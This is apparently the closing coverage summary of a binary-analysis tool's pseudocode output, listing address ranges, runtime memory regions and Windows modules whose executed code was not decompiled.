//   not written: sub_2b0aa (IsProcessorFeaturePresent): only jumps to the import IsProcessorFeaturePresent
//   not written: code at +0x1014 to +0x1019: it ran, and no function that is listed here reaches it
//   not written: code at +0x1023 to +0x1028: it ran, and no function that is listed here reaches it
//   not written: code at +0x104b to +0x1050: it ran, and no function that is listed here reaches it
//   not written: code at +0x1055 to +0x105a: it ran, and no function that is listed here reaches it
//   not written: code at +0x1082 to +0x108c: it ran, and no function that is listed here reaches it
//   not written: code at +0x10c8 to +0x10cd: it ran, and no function that is listed here reaches it
//   not written: code at +0x10d2 to +0x10d7: it ran, and no function that is listed here reaches it
//   not written: code at +0x10e6 to +0x10eb: it ran, and no function that is listed here reaches it
//   not written: code at +0x10f0 to +0x10f5: it ran, and no function that is listed here reaches it
//   not written: code at +0x1118 to +0x1127: it ran, and no function that is listed here reaches it
//   not written: code at +0x1145 to +0x114a: it ran, and no function that is listed here reaches it
//   not written: code at +0x12c0 to +0x12cb: it ran, and no function that is listed here reaches it
//   not written: code at +0x12d0 to +0x12db: it ran, and no function that is listed here reaches it
//   not written: code at +0x12e0 to +0x12eb: it ran, and no function that is listed here reaches it
//   not written: code at +0x12f0 to +0x12fb: it ran, and no function that is listed here reaches it
//   not written: code at +0x1300 to +0x130b: it ran, and no function that is listed here reaches it
//   not written: code at +0x1310 to +0x131b: it ran, and no function that is listed here reaches it
//   not written: code at +0x1320 to +0x132b: it ran, and no function that is listed here reaches it
//   not written: code at +0x1330 to +0x133b: it ran, and no function that is listed here reaches it
//   not written: code at +0x1340 to +0x134b: it ran, and no function that is listed here reaches it
//   not written: code at +0x1350 to +0x135b: it ran, and no function that is listed here reaches it
//   not written: code at +0x1360 to +0x136b: it ran, and no function that is listed here reaches it
//   not written: code at +0x1370 to +0x137b: it ran, and no function that is listed here reaches it
//   not written: code at +0x1380 to +0x138b: it ran, and no function that is listed here reaches it
//   not written: code at +0x1390 to +0x139b: it ran, and no function that is listed here reaches it
//   not written: code at +0x13a0 to +0x13ab: it ran, and no function that is listed here reaches it
//   not written: code at +0x13b0 to +0x13bb: it ran, and no function that is listed here reaches it
//   not written: code at +0x13c0 to +0x13cb: it ran, and no function that is listed here reaches it
//   not written: code at +0x13d0 to +0x13db: it ran, and no function that is listed here reaches it
//   not written: code at +0x13e0 to +0x13eb: it ran, and no function that is listed here reaches it
//   not written: code at +0x13f0 to +0x13fb: it ran, and no function that is listed here reaches it
//   not written: code at +0x1400 to +0x140b: it ran, and no function that is listed here reaches it
//   not written: code at +0x1410 to +0x141b: it ran, and no function that is listed here reaches it
//   not written: code at +0x1420 to +0x142b: it ran, and no function that is listed here reaches it
//   not written: code at +0x1430 to +0x143b: it ran, and no function that is listed here reaches it
//   not written: code at +0x68d0 to +0x68fe: it ran, and no function that is listed here reaches it
//   not written: code at +0x6980 to +0x69aa: it ran, and no function that is listed here reaches it
//   not written: code at +0x69d0 to +0x6a0a: it ran, and no function that is listed here reaches it
//   not written: code at +0x6a20 to +0x6a6e: it ran, and no function that is listed here reaches it
//   not written: code at +0x6ba0 to +0x6c18: it ran, and no function that is listed here reaches it
//   not written: code at +0x6c40 to +0x6c7c: it ran, and no function that is listed here reaches it
//   not written: code at +0x6c90 to +0x6cd2: it ran, and no function that is listed here reaches it
//   not written: code at +0x6cf0 to +0x6d1e: it ran, and no function that is listed here reaches it
//   not written: code at +0x6d50 to +0x6d7e: it ran, and no function that is listed here reaches it
//   not written: code at +0x6e50 to +0x6e72: it ran, and no function that is listed here reaches it
//   not written: code at +0x6e7b to +0x6e8e: it ran, and no function that is listed here reaches it
//   not written: code at +0x6f40 to +0x6f75: it ran, and no function that is listed here reaches it
//   not written: code at +0x7000 to +0x7026: it ran, and no function that is listed here reaches it
//   not written: code at +0x70c0 to +0x70e6: it ran, and no function that is listed here reaches it
//   not written: code at +0x8500 to +0x8505: it ran, and no function that is listed here reaches it
//   not written: code at +0x10de0 to +0x10e75: it ran, and no function that is listed here reaches it
//   not written: code at +0x10eb8 to +0x10ef9: it ran, and no function that is listed here reaches it
//   not written: code at +0x10efb to +0x10f59: it ran, and no function that is listed here reaches it
//   not written: code at +0x11912 to +0x11920: it ran, and no function that is listed here reaches it
//   not written: code at +0x1308b to +0x1309f: it ran, and no function that is listed here reaches it
//   not written: code at +0x130a5 to +0x130bd: it ran, and no function that is listed here reaches it
//   not written: code at +0x130db to +0x130fe: it ran, and no function that is listed here reaches it
//   not written: code at +0x173c1 to +0x173e4: it ran, and no function that is listed here reaches it
//   not written: code at +0x173e9 to +0x173f0: it ran, and no function that is listed here reaches it
//   not written: code at +0x222d4 to +0x222eb: it ran, and no function that is listed here reaches it
//   not written: code at +0x2a5c0 to +0x2a5d9: it ran, and no function that is listed here reaches it
//   not written: code at +0x2a608 to +0x2a610: it ran, and no function that is listed here reaches it
//   not written: code at +0x2a620 to +0x2a69f: it ran, and no function that is listed here reaches it
//   not written: code at +0x2a714 to +0x2a762: it ran, and no function that is listed here reaches it
//   not written: code at +0x2a774 to +0x2a784: it ran, and no function that is listed here reaches it
//   not written: code at +0x2a790 to +0x2a79c: it ran, and no function that is listed here reaches it
// code in memory of no module (allocated, unpacked or generated while it ran): 0 written of 13
//   not written: region 0x12420000, 2320 blocks ran: not part of this answer (ProtoPseudo <recording> --module memory:0x12420000)
//   not written: region 0x11be0000, 2299 blocks ran: not part of this answer (ProtoPseudo <recording> --module memory:0x11be0000)
//   not written: region 0x111c0000, 2223 blocks ran: not part of this answer (ProtoPseudo <recording> --module memory:0x111c0000)
//   not written: region 0x105d0000, 2106 blocks ran: not part of this answer (ProtoPseudo <recording> --module memory:0x105d0000)
//   not written: region 0x11540000, 2078 blocks ran: not part of this answer (ProtoPseudo <recording> --module memory:0x11540000)
//   not written: region 0x12330000, 2075 blocks ran: not part of this answer (ProtoPseudo <recording> --module memory:0x12330000)
//   not written: region 0x14ab0000, 1497 blocks ran: not part of this answer (ProtoPseudo <recording> --module memory:0x14ab0000)
//   not written: region 0xf190000, 1045 blocks ran: not part of this answer (ProtoPseudo <recording> --module memory:0xf190000)
//   not written: region 0x14790000, 650 blocks ran: not part of this answer (ProtoPseudo <recording> --module memory:0x14790000)
//   not written: region 0xc180000, 242 blocks ran: not part of this answer (ProtoPseudo <recording> --module memory:0xc180000)
//   not written: region 0xc100000, 64 blocks ran: not part of this answer (ProtoPseudo <recording> --module memory:0xc100000)
//   not written: region 0x356d0000, 13 blocks ran: not part of this answer (ProtoPseudo <recording> --module memory:0x356d0000)
//   not written: region 0x73ba0000, 1 blocks ran: not part of this answer (ProtoPseudo <recording> --module memory:0x73ba0000)
// other modules where code ran: 0 written of 46
//   not written: 46 modules of Windows: they are not the program: not read
